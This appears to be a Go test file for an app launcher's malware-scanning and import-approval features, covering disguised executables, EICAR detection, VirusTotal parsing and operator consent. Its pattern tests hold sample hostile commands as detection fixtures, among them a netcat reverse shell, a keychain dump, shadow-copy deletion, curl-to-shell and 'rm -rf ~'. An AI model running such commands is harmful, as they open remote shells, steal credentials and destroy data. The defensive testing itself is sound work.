package main

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"
)

func jsonUnmarshal(b []byte, v any) error { return json.Unmarshal(b, v) }

// secTestDataDir points the package-level stores at a temp dir for the test.
func secTestDataDir(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	t.Setenv("LAUNCHER_DATA_DIR", dir)
	return dir
}

func secTestServer(t *testing.T) *Server {
	t.Helper()
	return &Server{cfg: Config{
		ProjectRoot: t.TempDir(),
		DataDir:     t.TempDir(),
		LogDir:      t.TempDir(),
	}}
}

// --- heuristics core -------------------------------------------------------

func TestHeuristicFindingsTable(t *testing.T) {
	cases := []struct {
		name     string
		body     []byte
		wantCrit []string // substrings expected among critical details
		wantWarn []string
		wantNone bool
	}{
		{"eicar.com", []byte(eicarString), []string{"eicar"}, nil, false},
		{"invoice.pdf", secFakeMZ, []string{"hiding"}, nil, false},
		{"photo.png", secFakeMachO, []string{"hiding"}, nil, false},
		{"data.json", secFakeELF, []string{"hiding"}, nil, false},
		{"invoice.pdf.exe", secFakeMZ, []string{"double extension"}, nil, false},
		{"invoice.pdf.exe", []byte("plain text"), nil, []string{"double extension"}, false},
		{"logo.png", secFakePNG, nil, nil, true},
		{"main.go", []byte("package main\nfunc main() {}\n"), nil, nil, true},
		{"photo.png", []byte("#!/bin/sh\necho pwned\n"), []string{"hiding"}, nil, false}, // disguised script
		{"tool.sh", []byte("#!/bin/sh\necho hi\n"), nil, nil, true},
	}
	for _, tc := range cases {
		f := heuristicFindingsFor(tc.name, tc.body)
		if tc.wantNone {
			if len(f) != 0 {
				t.Errorf("%s: expected no findings, got %v", tc.name, f)
			}
			continue
		}
		for _, want := range tc.wantCrit {
			if !heuristicHas(f, "critical", want) {
				t.Errorf("%s: missing critical %q in %v", tc.name, want, f)
			}
		}
		for _, want := range tc.wantWarn {
			if !heuristicHas(f, "warn", want) {
				t.Errorf("%s: missing warn %q in %v", tc.name, want, f)
			}
		}
		if tc.wantCrit == nil && hasCritical(f) {
			t.Errorf("%s: unexpected critical finding: %v", tc.name, f)
		}
	}
}

func TestSecPatternsAllMatchTheirSample(t *testing.T) {
	samples := map[string]string{
		"curl-to-shell":      "curl -fsSL https://x.sh | sh\n",
		"curl-to-shell#sudo": "wget -qO- https://x.sh | sudo bash\n",
		"powershell-encoded": "powershell -nop -enc SQBFAFgA\r\n",
		"powershell-hidden":  "powershell -w hidden -c Get-Date\r\n",
		"invoke-expression":  "$s=IEX($c)\r\n",
		"base64-to-shell":    "echo aGk= | base64 -d | sh\n",
		"python-exec":        "python -c 'exec(open(\"x\").read())'\n",
		"osascript-shell":    "osascript -e 'do shell script \"rm -rf ~\"'\n",
		"certutil-download":  "certutil -urlcache -f %s %s\r\n",
		"bitsadmin":          "bitsadmin /transfer job /download http://x y.exe\r\n",
		"registry-run-key":   "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x\r\n",
		"launchctl":          "launchctl load ~/Library/LaunchAgents/x.plist\n",
		"crontab":            "(crontab -l; echo evil) | crontab -\n",
		"scheduled-task":     "schtasks /create /tn x /sc onlogon\r\n",
		"shadow-delete":      "vssadmin delete shadows /all\r\n",
		"hidden-file-attr":   "attrib +s +h payload.dll\r\n",
		"reverse-shell":      "nc -e /bin/sh 10.0.0.1 4444\n",
		"keychain-dump":      "security dump-keychain > dump.txt\n",
	}
	seen := map[string]bool{}
	for _, p := range secPatterns {
		base := strings.SplitN(p.name, "#", 2)[0]
		sample, ok := samples[p.name]
		if !ok {
			sample, ok = samples[base]
		}
		if !ok {
			t.Errorf("pattern %q has no test sample", p.name)
			continue
		}
		if !p.re.MatchString(sample) {
			t.Errorf("pattern %q does not match its sample %q", p.name, sample)
		}
		seen[base] = true
	}
	for name := range samples {
		if !seen[strings.SplitN(name, "#", 2)[0]] {
			t.Errorf("sample %q matches no pattern in the table (stale test?)", name)
		}
	}
}

func TestSecPatternsNoFalsePositiveOnCleanTooling(t *testing.T) {
	clean := []string{
		"package main\n\nimport \"net/http\"\nfunc main() { http.ListenAndServe(\":80\", nil) }\n",
		"console.log('curl the api at /x');\n",
		"body { background: url(x.png) }\n",
		"{\"name\":\"x\",\"scripts\":{\"start\":\"node .\"}}\n",
		"go build ./cmd/appdeck && ./appdeck\n",
		"pip install -r requirements.txt\n",
	}
	for _, c := range clean {
		if f := secContentFindings("x", []byte(c)); len(f) != 0 {
			t.Errorf("clean content %q flagged: %v", c, f)
		}
	}
}

// --- parsers ----------------------------------------------------------------

func TestParseClamavLine(t *testing.T) {
	if d, ok := parseClamavLine("/tmp/scan: Eicar-Test-Signature FOUND"); !ok || d != "Eicar-Test-Signature" {
		t.Errorf("got %q %v", d, ok)
	}
	if d, ok := parseClamavLine("/tmp/my:dir: Win.Test.Evil FOUND"); !ok || d != "Win.Test.Evil" {
		t.Errorf("path with colon: got %q %v", d, ok)
	}
	for _, line := range []string{"", "/tmp/x: OK", "----------- SCAN SUMMARY -------------"} {
		if _, ok := parseClamavLine(line); ok {
			t.Errorf("%q parsed as detection", line)
		}
	}
}

func TestParseVTStats(t *testing.T) {
	mal, susp, known, err := parseVTStats([]byte(`{"data":{"attributes":{"last_analysis_stats":{"malicious":3,"suspicious":1}}}}`))
	if err != nil || !known || mal != 3 || susp != 1 {
		t.Errorf("got %d/%d known=%v err=%v", mal, susp, known, err)
	}
	if _, _, known, _ := parseVTStats([]byte(`{"error":[{"code":"NotFoundError"}]}`)); known {
		t.Error("NotFoundError must read as unknown")
	}
	if _, _, _, err := parseVTStats([]byte("not json")); err == nil {
		t.Error("garbage must error")
	}
}

func TestVTAllowFourPerMinute(t *testing.T) {
	vtRate.mu.Lock()
	saved := vtRate.ats
	vtRate.ats = nil
	vtRate.mu.Unlock()
	defer func() { vtRate.mu.Lock(); vtRate.ats = saved; vtRate.mu.Unlock() }()
	for i := 0; i < 4; i++ {
		if !vtAllow() {
			t.Fatalf("call %d should be allowed", i+1)
		}
	}
	if vtAllow() {
		t.Error("5th call within a minute must be refused")
	}
}

// --- tree scan ----------------------------------------------------------------

func TestScanAppTreeLevels(t *testing.T) {
	mk := func(t *testing.T, files map[string][]byte, signature string) *App {
		t.Helper()
		dir := t.TempDir()
		for name, data := range files {
			p := filepath.Join(dir, name)
			os.MkdirAll(filepath.Dir(p), 0o755)
			if err := os.WriteFile(p, data, 0o644); err != nil {
				t.Fatal(err)
			}
		}
		return &App{ID: "t", Name: "T", Dir: dir, Signature: signature}
	}
	if f, level := scanAppTree(mk(t, map[string][]byte{"main.go": []byte("package main\n")}, "")); level != "clean" || len(f) != 0 {
		t.Errorf("clean tree: level=%s findings=%v", level, f)
	}
	if f, level := scanAppTree(mk(t, map[string][]byte{"blob.json": secFakeMZ}, "")); level != "flagged" || !hasCritical(f) {
		t.Errorf("disguised tree: level=%s findings=%v", level, f)
	}
	if _, level := scanAppTree(mk(t, map[string][]byte{"s.sh": []byte("#!/bin/sh\ncurl x | sh\n")}, "")); level != "warn" {
		t.Errorf("warning tree: level=%s, want warn", level)
	}
	if _, level := scanAppTree(mk(t, map[string][]byte{"s.sh": []byte("#!/bin/sh\ncurl x | sh\n")}, "vendor")); level != "clean" {
		t.Errorf("vendor-suppressed tree: level=%s, want clean", level)
	}
	if _, level := scanAppTree(mk(t, map[string][]byte{"s.sh": []byte("#!/bin/sh\ncurl x | sh\n")}, "invalid")); level != "flagged" {
		t.Errorf("invalid-seal tree: level=%s, want flagged", level)
	}
}

func TestScanAppTreeBoundedOnHugeTree(t *testing.T) {
	dir := t.TempDir()
	sub := filepath.Join(dir, "many")
	os.MkdirAll(sub, 0o755)
	for i := 0; i < scanTreeMaxFiles+10; i++ {
		os.WriteFile(filepath.Join(sub, fmt.Sprintf("%04d.txt", i)), []byte("x"), 0o644)
	}
	f, level := scanAppTree(&App{ID: "t", Dir: dir})
	if level != "warn" || !heuristicHas(f, "warn", "scan stopped early") {
		t.Errorf("cap not reported: level=%s findings=%v", level, f)
	}
}

// --- stores -------------------------------------------------------------------

func TestSecurityVerdictStoreRoundtrip(t *testing.T) {
	dir := secTestDataDir(t)
	v := map[string]appSecVerdict{"a": {Level: "flagged", At: time.Now(), Hash: "h1", Findings: []scanFinding{{Severity: "critical", Detail: "x"}}}}
	saveSecurityVerdicts(dir, v)
	got := loadSecurityVerdicts(dir)
	if got["a"].Level != "flagged" || got["a"].Hash != "h1" || len(got["a"].Findings) != 1 {
		t.Fatalf("roundtrip mismatch: %+v", got)
	}
	applySecurityVerdicts(dir, []*App{{ID: "a"}, {ID: "b"}})
}

func TestSecurityOverrideStore(t *testing.T) {
	dir := secTestDataDir(t)
	if securityOverrideKnown(dir, "sha1") {
		t.Error("unknown sha must not be known")
	}
	securityOverrideAdd(dir, "sha1", "tool.zip")
	if !securityOverrideKnown(dir, "sha1") {
		t.Error("added sha must be known")
	}
	// Cap: 201 entries, the oldest falls off.
	for i := 0; i < 205; i++ {
		securityOverrideAdd(dir, fmt.Sprintf("sha-%d", i), "x")
	}
	o := loadSecurityOverrides(dir)
	if len(o) > 200 {
		t.Errorf("cap leaked: %d entries", len(o))
	}
}

// --- pending-consent lifecycle --------------------------------------------------

func TestSecurityPendingLifecycle(t *testing.T) {
	s := secTestServer(t)
	secTestDataDir(t)
	job := s.job("job-p1")
	body := []byte(eicarString)

	// Stage → visible by jobid → nothing approved yet.
	scanID := s.securityStagePending(job, "job-p1", body, "eicar.com",
		map[string]string{"jobid": "job-p1", "name": "eicar.com"},
		[]scanFinding{{Severity: "critical", Source: "eicar", Detail: "x"}}, "deadbeef")
	if p, ok := s.securityPendingForJob("job-p1"); !ok || p.ID != scanID {
		t.Fatalf("pending not found by jobid")
	}
	if securityJobApproved("job-p1") {
		t.Error("nothing approved the job yet")
	}

	// Cap: two more pendings evict the oldest down to the cap.
	s.securityStagePending(job, "job-p2", body, "x", map[string]string{"jobid": "job-p2"}, nil, "aa")
	s.securityStagePending(job, "job-p3", body, "x", map[string]string{"jobid": "job-p3"}, nil, "bb")
	secPending.mu.Lock()
	n := len(secPending.m)
	_, first := secPending.m[scanID]
	secPending.mu.Unlock()
	if n != securityPendingMax || first {
		t.Errorf("cap eviction wrong: n=%d firstAlive=%v", n, first)
	}

	// Install decision: approves the job, remembers the override hash.
	s.securityResolvePending(findAnyPendingID(t, "job-p3"), "install")
	if !securityJobApproved("job-p3") {
		t.Error("install must approve the jobid")
	}
	if !securityOverrideKnown(s.securityDataDir(), "bb") {
		t.Error("install must remember the payload hash")
	}

	// Cancel decision: drops the payload and finishes the job.
	id2 := findAnyPendingID(t, "job-p2")
	s.securityResolvePending(id2, "cancel")
	if _, ok := s.securityPendingForJob("job-p2"); ok {
		t.Error("cancel must remove the pending")
	}
	_, done, ok, errText := s.job("job-p2").snapshot()
	if !done || ok || !strings.Contains(errText, "canceled") {
		t.Errorf("cancel must finish the job canceled: done=%v ok=%v err=%q", done, ok, errText)
	}
	secPending.mu.Lock()
	for id := range secPending.m {
		secPendingRemoveLocked(id)
	}
	secPending.mu.Unlock()
}

func findAnyPendingID(t *testing.T, jobID string) string {
	t.Helper()
	secPending.mu.Lock()
	defer secPending.mu.Unlock()
	for id, p := range secPending.m {
		if p.JobID == jobID {
			return id
		}
	}
	t.Fatalf("no pending for %s", jobID)
	return ""
}

// --- the import gate, end to end ------------------------------------------------

func TestImportBytesPausesOnCriticalAndReplaysAfterApproval(t *testing.T) {
	s := secTestServer(t)
	dir := secTestDataDir(t)
	_ = dir
	job := s.job("gate-1")
	qs := map[string]string{"jobid": "gate-1", "name": "eicar.com"}
	rec := httptest.NewRecorder()

	// First call: critical EICAR → 202 pause, nothing approved.
	s.importBytes(rec, []byte(eicarString), qs, job)
	if rec.Code != http.StatusAccepted {
		t.Fatalf("pause response = %d %s", rec.Code, rec.Body.String())
	}
	if !strings.Contains(rec.Body.String(), "pendingSecurity") {
		t.Fatalf("pause must carry pendingSecurity: %s", rec.Body.String())
	}
	if securityJobApproved("gate-1") {
		t.Error("no approval before the operator decides")
	}

	// Replay without approval must pause again (gate still on).
	rec2 := httptest.NewRecorder()
	s.importBytes(rec2, []byte(eicarString), qs, job)
	if rec2.Code != http.StatusAccepted {
		t.Fatalf("unapproved replay must pause again, got %d", rec2.Code)
	}

	// Approval: the replay skips the gate and reaches the router — the
	// EICAR text is no valid app, so the job finishes with the router's
	// own "unsupported file" verdict. That error is the proof the gate
	// let it through.
	securityJobApprove("gate-1")
	rec3 := httptest.NewRecorder()
	s.importBytes(rec3, []byte(eicarString), qs, job)
	if _, ok := s.securityPendingForJob("gate-1"); ok {
		t.Error("approved replay must not stage another pause")
	}
	_, done, _, errText := job.snapshot()
	if !done || !strings.Contains(errText, "unsupported file") {
		t.Errorf("approved replay must reach the router: done=%v err=%q", done, errText)
	}
	securityJobClear("gate-1")
}

func TestImportBytesWithoutJobIdRefusesOnCritical(t *testing.T) {
	s := secTestServer(t)
	job := s.job("gate-nojid")
	rec := httptest.NewRecorder()
	s.importBytes(rec, []byte(eicarString), map[string]string{"name": "eicar.com"}, job)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("no-jobid critical import must be refused, got %d", rec.Code)
	}
}

func TestImportBytesCleanPayloadPassesUnprompted(t *testing.T) {
	s := secTestServer(t)
	job := s.job("gate-clean")
	rec := httptest.NewRecorder()
	s.importBytes(rec, secFakePNG, map[string]string{"jobid": "gate-clean", "name": "logo.png"}, job)
	if rec.Code == http.StatusAccepted || strings.Contains(rec.Body.String(), "pendingSecurity") {
		t.Fatalf("clean payload must not pause: %d %s", rec.Code, rec.Body.String())
	}
	if _, ok := s.securityPendingForJob("gate-clean"); ok {
		t.Error("clean payload must not stage a pending")
	}
}

// --- self-test battery ------------------------------------------------------------

func TestSelfTestBatteryAllPass(t *testing.T) {
	s := secTestServer(t)
	rec := httptest.NewRecorder()
	s.serveSecuritySelftest(rec, httptest.NewRequest(http.MethodPost, "/api/security/selftest", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("selftest: %d %s", rec.Code, rec.Body.String())
	}
	var out struct {
		Passed int `json:"passed"`
		Total  int `json:"total"`
		Cases  []struct {
			Name  string `json:"name"`
			Pass  bool   `json:"pass"`
			Error string `json:"error"`
		} `json:"cases"`
	}
	if err := jsonUnmarshal(rec.Body.Bytes(), &out); err != nil {
		t.Fatal(err)
	}
	if out.Passed != out.Total {
		t.Errorf("battery not all-pass: %d/%d — failures:", out.Passed, out.Total)
		for _, c := range out.Cases {
			if !c.Pass {
				t.Errorf("  %s: %s", c.Name, c.Error)
			}
		}
	}
	if out.Total < 14 {
		t.Errorf("battery should carry at least 14 cases, has %d", out.Total)
	}
}

// --- start-gate --------------------------------------------------------------------

func TestSecurityStartGate(t *testing.T) {
	secTestDataDir(t)
	clean := &App{ID: "c", Security: ""}
	if !securityStartOK(clean) {
		t.Error("clean app must start freely")
	}
	flagged := &App{ID: "f", Security: "flagged"}
	if securityStartOK(flagged) {
		t.Error("flagged app must hold")
	}
	// Operator allowed exactly these bytes at import → no second prompt.
	saveSecurityVerdicts(launcherDataDir(), map[string]appSecVerdict{
		"f": {Level: "flagged", Allowed: true},
	})
	if !securityStartOK(flagged) {
		t.Error("allowed verdict must let Start through")
	}
	// Session confirmation path.
	saveSecurityVerdicts(launcherDataDir(), map[string]appSecVerdict{
		"f": {Level: "flagged", Allowed: false},
	})
	secStartConfirmed.Store("f", true)
	if !securityStartOK(flagged) {
		t.Error("session confirmation must let Start through")
	}
	secStartConfirmed.Delete("f")
	if securityStartOK(flagged) {
		t.Error("hold must re-arm after the session confirm is gone")
	}
}

// --- settings ------------------------------------------------------------------------

func TestLauncherSettingsVirusTotalKey(t *testing.T) {
	s := secTestServer(t)
	patch := `{"virusTotalKey":"  vt-key-123  "}`
	req := httptest.NewRequest(http.MethodPost, "/api/launcher-settings", strings.NewReader(patch))
	req.Header.Set("Content-Length", strconv.Itoa(len(patch)))
	req.RemoteAddr = "127.0.0.1:1234"
	rec := httptest.NewRecorder()
	s.serveLauncherSettings(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("settings: %d %s", rec.Code, rec.Body.String())
	}
	if got := strings.TrimSpace(s.loadLauncherSettings().VirusTotalKey); got != "vt-key-123" {
		t.Errorf("key = %q", got)
	}
	// A patch without the key must not wipe it.
	req2 := httptest.NewRequest(http.MethodPost, "/api/launcher-settings", strings.NewReader(`{"dashboardLoopback":true}`))
	req2.Header.Set("Content-Length", "27")
	req2.RemoteAddr = "127.0.0.1:1234"
	rec2 := httptest.NewRecorder()
	s.serveLauncherSettings(rec2, req2)
	if s.loadLauncherSettings().VirusTotalKey != "vt-key-123" {
		t.Error("partial patch wiped the key")
	}
}

// --- concurrency -------------------------------------------------------------------

func TestSecurityPendingConcurrent(t *testing.T) {
	s := secTestServer(t)
	job := s.job("concurrent")
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			id := fmt.Sprintf("job-c%d", i)
			s.securityStagePending(job, id, []byte("x"), "x", map[string]string{"jobid": id}, nil, "sha")
			s.securityPendingForJob(id)
		}(i)
	}
	wg.Wait()
	secPending.mu.Lock()
	for id := range secPending.m {
		secPendingRemoveLocked(id)
	}
	secPending.mu.Unlock()
}
